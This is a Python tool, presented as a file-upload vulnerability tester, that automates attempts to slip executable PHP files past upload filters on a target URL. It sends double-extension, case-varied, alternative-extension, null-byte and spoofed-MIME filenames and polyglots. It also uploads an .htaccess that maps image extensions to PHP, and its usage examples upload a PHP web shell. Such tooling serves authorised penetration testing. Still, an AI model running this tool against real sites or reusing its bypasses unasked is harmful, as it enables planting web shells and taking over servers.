#!/usr/bin/env python3
"""
File Upload Vulnerability Testing Tool
Automated testing for file upload bypass techniques
Author: Security Testing Team
Version: 2.0
"""

import requests
import os
import sys
import argparse
from urllib.parse import urljoin
import json
from datetime import datetime
import mimetypes

class Colors:
    """Terminal color codes"""
    HEADER = '\033[95m'
    OKBLUE = '\033[94m'
    OKCYAN = '\033[96m'
    OKGREEN = '\033[92m'
    WARNING = '\033[93m'
    FAIL = '\033[91m'
    ENDC = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

class FileUploadTester:
    def __init__(self, target_url, upload_param='file', results_dir='../results'):
        self.target_url = target_url
        self.upload_param = upload_param
        self.results_dir = results_dir
        self.test_results = []
        self.session = requests.Session()
        
        # Create results directory if it doesn't exist
        os.makedirs(results_dir, exist_ok=True)
        
    def print_banner(self):
        """Print tool banner"""
        banner = rf"""
{Colors.OKBLUE}{'='*70}
   _____ _   _ ____                   _   _____         _            
  |  ___| | | |  _ \ _   _ _ __   ___| |_|_   _|__  ___| |_ ___ _ __ 
  | |_  | | | | |_) | | | | '_ \ / _ \ __| | |/ _ \/ __| __/ _ \ '__|
  |  _| | |_| |  __/| |_| | | | |  __/ |_  | |  __/\__ \ ||  __/ |   
  |_|    \___/|_|    \__,_|_| |_|\___|\__| |_|\___||___/\__\___|_|   
                                                                      
  File Upload Vulnerability Assessment Tool v2.0
  Target: {self.target_url}
{'='*70}{Colors.ENDC}
        """
        print(banner)
    
    def log_result(self, test_name, status, details):
        """Log test result"""
        result = {
            'timestamp': datetime.now().isoformat(),
            'test': test_name,
            'status': status,
            'details': details
        }
        self.test_results.append(result)
        
        # Print result
        status_color = Colors.OKGREEN if status == 'SUCCESS' else Colors.FAIL if status == 'FAILED' else Colors.WARNING
        print(f"\n[{status_color}{status}{Colors.ENDC}] {test_name}")
        print(f"  └─ {details}")
    
    def test_direct_upload(self, file_path, filename=None):
        """Test 1: Direct file upload with original extension"""
        if filename is None:
            filename = os.path.basename(file_path)
        
        try:
            with open(file_path, 'rb') as f:
                files = {self.upload_param: (filename, f)}
                response = self.session.post(self.target_url, files=files)
                
            if response.status_code == 200:
                self.log_result(
                    "Direct Upload Test",
                    "SUCCESS",
                    f"File '{filename}' uploaded successfully (Status: {response.status_code})"
                )
                return True
            else:
                self.log_result(
                    "Direct Upload Test",
                    "FAILED",
                    f"Upload rejected (Status: {response.status_code})"
                )
                return False
        except Exception as e:
            self.log_result("Direct Upload Test", "ERROR", str(e))
            return False
    
    def test_double_extension(self, file_path):
        """Test 2: Double extension bypass (.php.jpg)"""
        base_name = os.path.basename(file_path)
        name, ext = os.path.splitext(base_name)
        
        variations = [
            f"{name}{ext}.jpg",
            f"{name}{ext}.png",
            f"{name}{ext}.gif",
            f"{name}.jpg{ext}",
        ]
        
        for variant in variations:
            try:
                with open(file_path, 'rb') as f:
                    files = {self.upload_param: (variant, f)}
                    response = self.session.post(self.target_url, files=files)
                
                if response.status_code == 200:
                    self.log_result(
                        f"Double Extension Test",
                        "SUCCESS",
                        f"Uploaded with filename: {variant}"
                    )
                    return True
            except Exception as e:
                self.log_result(f"Double Extension Test ({variant})", "ERROR", str(e))
        
        self.log_result("Double Extension Test", "FAILED", "All variations rejected")
        return False
    
    def test_case_manipulation(self, file_path):
        """Test 3: Case manipulation bypass (.PHP, .PhP, .pHp)"""
        base_name = os.path.basename(file_path)
        name, ext = os.path.splitext(base_name)
        
        variations = [
            f"{name}.PHP",
            f"{name}.PhP",
            f"{name}.pHp",
            f"{name}.Php",
        ]
        
        for variant in variations:
            try:
                with open(file_path, 'rb') as f:
                    files = {self.upload_param: (variant, f)}
                    response = self.session.post(self.target_url, files=files)
                
                if response.status_code == 200:
                    self.log_result(
                        f"Case Manipulation Test",
                        "SUCCESS",
                        f"Uploaded with filename: {variant}"
                    )
                    return True
            except Exception as e:
                self.log_result(f"Case Manipulation Test ({variant})", "ERROR", str(e))
        
        self.log_result("Case Manipulation Test", "FAILED", "All variations rejected")
        return False
    
    def test_alternative_extensions(self, file_path):
        """Test 4: Alternative PHP extensions (.phtml, .php3, .php4, .php5)"""
        base_name = os.path.basename(file_path)
        name, ext = os.path.splitext(base_name)
        
        variations = [
            f"{name}.phtml",
            f"{name}.pht",
            f"{name}.php3",
            f"{name}.php4",
            f"{name}.php5",
            f"{name}.phps",
            f"{name}.phar",
        ]
        
        for variant in variations:
            try:
                with open(file_path, 'rb') as f:
                    files = {self.upload_param: (variant, f)}
                    response = self.session.post(self.target_url, files=files)
                
                if response.status_code == 200:
                    self.log_result(
                        f"Alternative Extension Test",
                        "SUCCESS",
                        f"Uploaded with filename: {variant}"
                    )
                    return True
            except Exception as e:
                self.log_result(f"Alternative Extension Test ({variant})", "ERROR", str(e))
        
        self.log_result("Alternative Extension Test", "FAILED", "All variations rejected")
        return False
    
    def test_null_byte_injection(self, file_path):
        """Test 5: Null byte injection (.php%00.jpg)"""
        base_name = os.path.basename(file_path)
        name, ext = os.path.splitext(base_name)
        
        variations = [
            f"{name}{ext}%00.jpg",
            f"{name}{ext}\x00.jpg",
            f"{name}%00{ext}.jpg",
        ]
        
        for variant in variations:
            try:
                with open(file_path, 'rb') as f:
                    files = {self.upload_param: (variant, f)}
                    response = self.session.post(self.target_url, files=files)
                
                if response.status_code == 200:
                    self.log_result(
                        f"Null Byte Injection Test",
                        "SUCCESS",
                        f"Uploaded with filename: {variant}"
                    )
                    return True
            except Exception as e:
                self.log_result(f"Null Byte Injection Test ({variant})", "ERROR", str(e))
        
        self.log_result("Null Byte Injection Test", "FAILED", "All variations rejected")
        return False
    
    def test_mime_type_bypass(self, file_path):
        """Test 6: MIME type manipulation"""
        filename = os.path.basename(file_path)
        
        mime_types = [
            'image/jpeg',
            'image/png',
            'image/gif',
            'application/octet-stream',
            'text/plain',
        ]
        
        for mime_type in mime_types:
            try:
                with open(file_path, 'rb') as f:
                    files = {self.upload_param: (filename, f, mime_type)}
                    response = self.session.post(self.target_url, files=files)
                
                if response.status_code == 200:
                    self.log_result(
                        f"MIME Type Bypass Test",
                        "SUCCESS",
                        f"Uploaded with MIME type: {mime_type}"
                    )
                    return True
            except Exception as e:
                self.log_result(f"MIME Type Bypass Test ({mime_type})", "ERROR", str(e))
        
        self.log_result("MIME Type Bypass Test", "FAILED", "All MIME types rejected")
        return False
    
    def test_content_type_polyglot(self, polyglot_path):
        """Test 7: Polyglot file upload"""
        filename = os.path.basename(polyglot_path)
        
        try:
            with open(polyglot_path, 'rb') as f:
                # Try with image MIME type
                files = {self.upload_param: (filename, f, 'image/gif')}
                response = self.session.post(self.target_url, files=files)
            
            if response.status_code == 200:
                self.log_result(
                    "Polyglot File Test",
                    "SUCCESS",
                    f"Polyglot file '{filename}' uploaded successfully"
                )
                return True
            else:
                self.log_result(
                    "Polyglot File Test",
                    "FAILED",
                    f"Upload rejected (Status: {response.status_code})"
                )
                return False
        except Exception as e:
            self.log_result("Polyglot File Test", "ERROR", str(e))
            return False
    
    def test_htaccess_upload(self):
        """Test 8: .htaccess upload for PHP execution in upload directory"""
        htaccess_content = b"""
AddType application/x-httpd-php .jpg
AddType application/x-httpd-php .png
AddType application/x-httpd-php .gif
"""
        
        try:
            files = {self.upload_param: ('.htaccess', htaccess_content, 'text/plain')}
            response = self.session.post(self.target_url, files=files)
            
            if response.status_code == 200:
                self.log_result(
                    ".htaccess Upload Test",
                    "SUCCESS",
                    ".htaccess file uploaded successfully - may enable PHP execution for images"
                )
                return True
            else:
                self.log_result(
                    ".htaccess Upload Test",
                    "FAILED",
                    f"Upload rejected (Status: {response.status_code})"
                )
                return False
        except Exception as e:
            self.log_result(".htaccess Upload Test", "ERROR", str(e))
            return False
    
    def run_all_tests(self, payload_file, polyglot_file=None):
        """Run all upload bypass tests"""
        self.print_banner()
        print(f"\n{Colors.HEADER}[*] Starting comprehensive upload tests...{Colors.ENDC}\n")
        
        tests = [
            (self.test_direct_upload, [payload_file]),
            (self.test_double_extension, [payload_file]),
            (self.test_case_manipulation, [payload_file]),
            (self.test_alternative_extensions, [payload_file]),
            (self.test_null_byte_injection, [payload_file]),
            (self.test_mime_type_bypass, [payload_file]),
            (self.test_htaccess_upload, []),
        ]
        
        if polyglot_file and os.path.exists(polyglot_file):
            tests.append((self.test_content_type_polyglot, [polyglot_file]))
        
        # Run all tests
        for test_func, args in tests:
            test_func(*args)
        
        # Save results
        self.save_results()
        
        # Print summary
        self.print_summary()
    
    def save_results(self):
        """Save test results to JSON file"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        results_file = os.path.join(self.results_dir, f"test_results_{timestamp}.json")
        
        with open(results_file, 'w') as f:
            json.dump(self.test_results, f, indent=4)
        
        print(f"\n{Colors.OKCYAN}[*] Results saved to: {results_file}{Colors.ENDC}")
    
    def print_summary(self):
        """Print test summary"""
        success_count = sum(1 for r in self.test_results if r['status'] == 'SUCCESS')
        failed_count = sum(1 for r in self.test_results if r['status'] == 'FAILED')
        error_count = sum(1 for r in self.test_results if r['status'] == 'ERROR')
        
        print(f"\n{Colors.BOLD}{'='*70}")
        print("TEST SUMMARY")
        print('='*70)
        print(f"{Colors.OKGREEN}✓ Successful Tests: {success_count}{Colors.ENDC}")
        print(f"{Colors.FAIL}✗ Failed Tests: {failed_count}{Colors.ENDC}")
        print(f"{Colors.WARNING}⚠ Errors: {error_count}{Colors.ENDC}")
        print(f"{'='*70}{Colors.ENDC}\n")

def main():
    parser = argparse.ArgumentParser(
        description='File Upload Vulnerability Testing Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 upload_tests.py -u http://target.com/upload.php -f ../payloads/webshells/php/simple_shell.php
  python3 upload_tests.py -u http://target.com/upload.php -f ../payloads/webshells/php/simple_shell.php -p ../payloads/polyglots/gif_php_polyglot.php
  python3 upload_tests.py -u http://target.com/upload.php -f ../payloads/webshells/php/simple_shell.php --param upload_file
        """
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target upload URL')
    parser.add_argument('-f', '--file', required=True, help='Payload file to upload')
    parser.add_argument('-p', '--polyglot', help='Polyglot file to test')
    parser.add_argument('--param', default='file', help='Upload parameter name (default: file)')
    parser.add_argument('-o', '--output', default='../results', help='Results output directory')
    
    args = parser.parse_args()
    
    # Check if payload file exists
    if not os.path.exists(args.file):
        print(f"{Colors.FAIL}[!] Error: Payload file '{args.file}' not found{Colors.ENDC}")
        sys.exit(1)
    
    # Initialize tester
    tester = FileUploadTester(args.url, args.param, args.output)
    
    # Run tests
    tester.run_all_tests(args.file, args.polyglot)

if __name__ == "__main__":
    main()
